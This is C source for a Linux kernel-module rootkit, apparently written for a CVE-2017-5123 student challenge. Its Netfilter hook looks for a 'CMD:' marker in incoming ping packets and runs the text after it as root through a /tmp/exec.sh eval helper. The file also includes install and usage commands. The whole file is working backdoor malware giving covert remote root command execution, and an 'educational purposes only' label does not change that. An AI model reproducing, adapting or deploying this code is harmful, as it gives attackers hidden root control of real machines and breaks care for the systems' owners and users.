/*
 * rootkit.c - Loadable Kernel Module (LKM) Rootkit (Final Version)
 *
 * DESCRIPTION:
 * A Netfilter-based rootkit that intercepts incoming ICMP (ping) packets.
 * When a ping packet containing "CMD:<command>" is received, the command
 * is executed as root using call_usermodehelper() via a workqueue.
 *
 * HOW IT WORKS:
 * 1. Registers a Netfilter hook at NF_INET_LOCAL_IN
 * 2. Intercepts every incoming ICMP packet
 * 3. Searches the packet data field for the magic prefix "CMD:"
 * 4. Extracts the command after "CMD:"
 * 5. Schedules command execution via workqueue (process context)
 * 6. Command runs as root via call_usermodehelper()
 * 7. Output saved to /tmp/output via /tmp/exec.sh helper script
 *
 * USAGE:
 * Compile:   make
 * Install:   sudo insmod rootkit.ko
 * Test:      sudo nping --icmp -c 1 --data-string "CMD:whoami" <target_ip>
 * Uninstall: sudo rmmod rootkit
 *
 * PREREQUISITE:
 * Create /tmp/exec.sh on the target:
 *   #!/bin/bash
 *   eval "$1" > /tmp/output 2>&1
 *
 * Part of CVE-2017-5123 challenge - for educational purposes only.
 */

/* ============================================================
 * SECTION 1: HEADERS
 * ============================================================ */

#include <linux/module.h>           /* Core LKM: module_init, module_exit */
#include <linux/kernel.h>           /* Kernel logging: printk() */
#include <linux/netfilter.h>        /* Netfilter framework */
#include <linux/netfilter_ipv4.h>   /* IPv4 hook points */
#include <linux/ip.h>               /* IP header structure: iphdr */
#include <linux/icmp.h>             /* ICMP header structure: icmphdr */
#include <linux/skbuff.h>           /* Socket buffer: sk_buff */
#include <linux/init.h>             /* __init and __exit macros */
#include <linux/workqueue.h>        /* Workqueue for deferred execution */
#include <linux/slab.h>             /* Kernel memory allocation: kmalloc */

/* ============================================================
 * SECTION 2: MODULE METADATA
 * ============================================================ */

MODULE_LICENSE("GPL");
MODULE_AUTHOR("Student");
MODULE_DESCRIPTION("ICMP Rootkit - Educational purposes only");

/* ============================================================
 * SECTION 3: DEFINITIONS
 * Magic prefix the attacker puts in ping data field
 * Example: nping --data-string "CMD:whoami" <target>
 * ============================================================ */

#define MAGIC_CMD "CMD:"    /* Magic prefix to identify commands */
#define MAGIC_LEN 4         /* Length of "CMD:" */

/* ============================================================
 * SECTION 4: NETFILTER HOOK REGISTRATION STRUCTURE
 * Tells the kernel which function to call for each packet
 * ============================================================ */

static struct nf_hook_ops icmp_hook_ops;

/* ============================================================
 * SECTION 5: WORKQUEUE STRUCTURE
 *
 * WHY WORKQUEUE?
 * The Netfilter hook runs in softirq (interrupt) context which
 * cannot block or sleep. call_usermodehelper() needs process
 * context to work correctly. Without a workqueue, the kernel
 * freezes/deadlocks when trying to execute commands.
 *
 * The workqueue defers command execution from interrupt context
 * to a safe process context, preventing the kernel from freezing.
 * ============================================================ */

struct cmd_work {
    struct work_struct work;    /* Workqueue structure */
    char command[256];          /* Command to execute */
};

/*
 * exec_cmd() - Runs in process context via workqueue
 * Executes the command using /tmp/exec.sh helper script
 * which saves output to /tmp/output
 */
static void exec_cmd(struct work_struct *work)
{
    struct cmd_work *cmd = container_of(work, struct cmd_work, work);

    /*
     * Use /tmp/exec.sh helper script to:
     * 1. Execute the command
     * 2. Redirect output to /tmp/output
     * The script contains: eval "$1" > /tmp/output 2>&1
     */
    char *argv[] = {"/tmp/exec.sh", cmd->command, NULL};
    char *envp[] = {
        "HOME=/",
        "PATH=/sbin:/bin:/usr/sbin:/usr/bin",
        NULL
    };

    printk(KERN_INFO "rootkit: executing command: %s\n", cmd->command);

    /* Execute command as root - runs with uid=0 from kernel space */
    call_usermodehelper(argv[0], argv, envp, UMH_WAIT_PROC);

    /* Free the allocated memory */
    kfree(cmd);
}

/* ============================================================
 * SECTION 6: NETFILTER HOOK FUNCTION
 *
 * This is called by the kernel for EVERY incoming packet.
 * It filters for ICMP ping packets containing "CMD:" and
 * schedules command execution via the workqueue.
 * ============================================================ */

static unsigned int icmp_hook(void *priv,
                              struct sk_buff *skb,
                              const struct nf_hook_state *state)
{
    struct iphdr   *ip_header;      /* IP header pointer */
    struct icmphdr *icmp_header;    /* ICMP header pointer */
    unsigned char  *data;           /* Pointer to packet data field */
    int data_len;                   /* Length of data field */
    int i;                          /* Loop counter for CMD: search */

    /* ── Step 1: Get IP header ── */
    ip_header = ip_hdr(skb);
    if (!ip_header)
        return NF_ACCEPT;

    /* ── Step 2: Filter for ICMP packets only (protocol = 1) ── */
    if (ip_header->protocol != IPPROTO_ICMP)
        return NF_ACCEPT;

    /* ── Step 3: Linearize packet data into contiguous memory ──
     * Packet data may be fragmented in memory. skb_linearize()
     * ensures all data is in one contiguous block so we can
     * safely read it with memcmp() and memcpy()
     */
    if (skb_linearize(skb) < 0)
        return NF_ACCEPT;

    /* ── Step 4: Re-get headers after linearize ──
     * skb_linearize() may move data in memory,
     * so we must re-fetch the header pointers
     */
    ip_header   = ip_hdr(skb);
    icmp_header = (struct icmphdr *)((unsigned char *)ip_header
                  + ip_header->ihl * 4);

    if (!icmp_header)
        return NF_ACCEPT;

    /* ── Step 5: Accept both Echo Request (8) and Echo Reply (0) ──
     * NF_INET_LOCAL_IN catches the reply (type=0) when the VM
     * pings itself. We accept both to handle all cases.
     */
    if (icmp_header->type != ICMP_ECHO &&
        icmp_header->type != ICMP_ECHOREPLY)
        return NF_ACCEPT;

    /* ── Step 6: Get data field (comes right after ICMP header) ── */
    data     = (unsigned char *)icmp_header + sizeof(struct icmphdr);
    data_len = ntohs(ip_header->tot_len)    /* Total IP packet length */
               - ip_header->ihl * 4         /* Minus IP header */
               - sizeof(struct icmphdr);    /* Minus ICMP header */

    if (data_len <= MAGIC_LEN)
        return NF_ACCEPT;

    /* ── Step 7: Search for "CMD:" anywhere in the data field ──
     * We search through all bytes because nping may add headers
     * before our data, so CMD: might not always be at offset 0
     */
    for (i = 0; i < data_len - MAGIC_LEN; i++) {
        if (memcmp(data + i, MAGIC_CMD, MAGIC_LEN) == 0) {

            /* ── Step 8: Extract command after "CMD:" ── */
            struct cmd_work *cmd;
            int cmd_len;
            int j;

            /* Allocate memory for work item (GFP_ATOMIC = no sleep) */
            cmd = kmalloc(sizeof(struct cmd_work), GFP_ATOMIC);
            if (!cmd)
                return NF_ACCEPT;

            /* Copy command string after "CMD:" */
            cmd_len = data_len - i - MAGIC_LEN;
            if (cmd_len >= (int)sizeof(cmd->command))
                cmd_len = sizeof(cmd->command) - 1;

            memcpy(cmd->command, data + i + MAGIC_LEN, cmd_len);
            cmd->command[cmd_len] = '\0';

            /* ── Step 9: Strip trailing non-printable characters ──
             * nping may pad the data with null bytes or garbage.
             * We remove anything that is not a printable ASCII char.
             */
            for (j = cmd_len - 1; j >= 0; j--) {
                if (cmd->command[j] < 0x20 || cmd->command[j] > 0x7e)
                    cmd->command[j] = '\0';
                else
                    break;
            }

            /* ── Step 10: Schedule execution via workqueue ──
             * CRITICAL: We cannot call call_usermodehelper() directly
             * here because we are in softirq (interrupt) context.
             * schedule_work() defers execution to process context
             * where it is safe to block and run user-space programs.
             */
            INIT_WORK(&cmd->work, exec_cmd);
            schedule_work(&cmd->work);

            return NF_ACCEPT;
        }
    }

    /* No CMD: found — let packet pass normally */
    return NF_ACCEPT;
}

/* ============================================================
 * SECTION 7: MODULE INIT
 * Called when: sudo insmod rootkit.ko
 * Registers the Netfilter hook with the kernel
 * ============================================================ */

static int __init rootkit_init(void)
{
    icmp_hook_ops.hook     = icmp_hook;         /* Our hook function */
    icmp_hook_ops.pf       = PF_INET;           /* IPv4 packets */
    icmp_hook_ops.hooknum  = NF_INET_LOCAL_IN;  /* Incoming packets */
    icmp_hook_ops.priority = NF_IP_PRI_FIRST;   /* Highest priority */

    nf_register_net_hook(&init_net, &icmp_hook_ops);
    printk(KERN_INFO "rootkit: module loaded, ICMP hook active\n");
    return 0;
}

/* ============================================================
 * SECTION 8: MODULE EXIT
 * Called when: sudo rmmod rootkit
 * Unregisters the Netfilter hook from the kernel
 * ============================================================ */

static void __exit rootkit_exit(void)
{
    nf_unregister_net_hook(&init_net, &icmp_hook_ops);
    printk(KERN_INFO "rootkit: module unloaded, ICMP hook removed\n");
}

/* ============================================================
 * SECTION 9: REGISTER INIT AND EXIT FUNCTIONS
 * ============================================================ */

module_init(rootkit_init);  /* Called on: sudo insmod rootkit.ko */
module_exit(rootkit_exit);  /* Called on: sudo rmmod rootkit      */
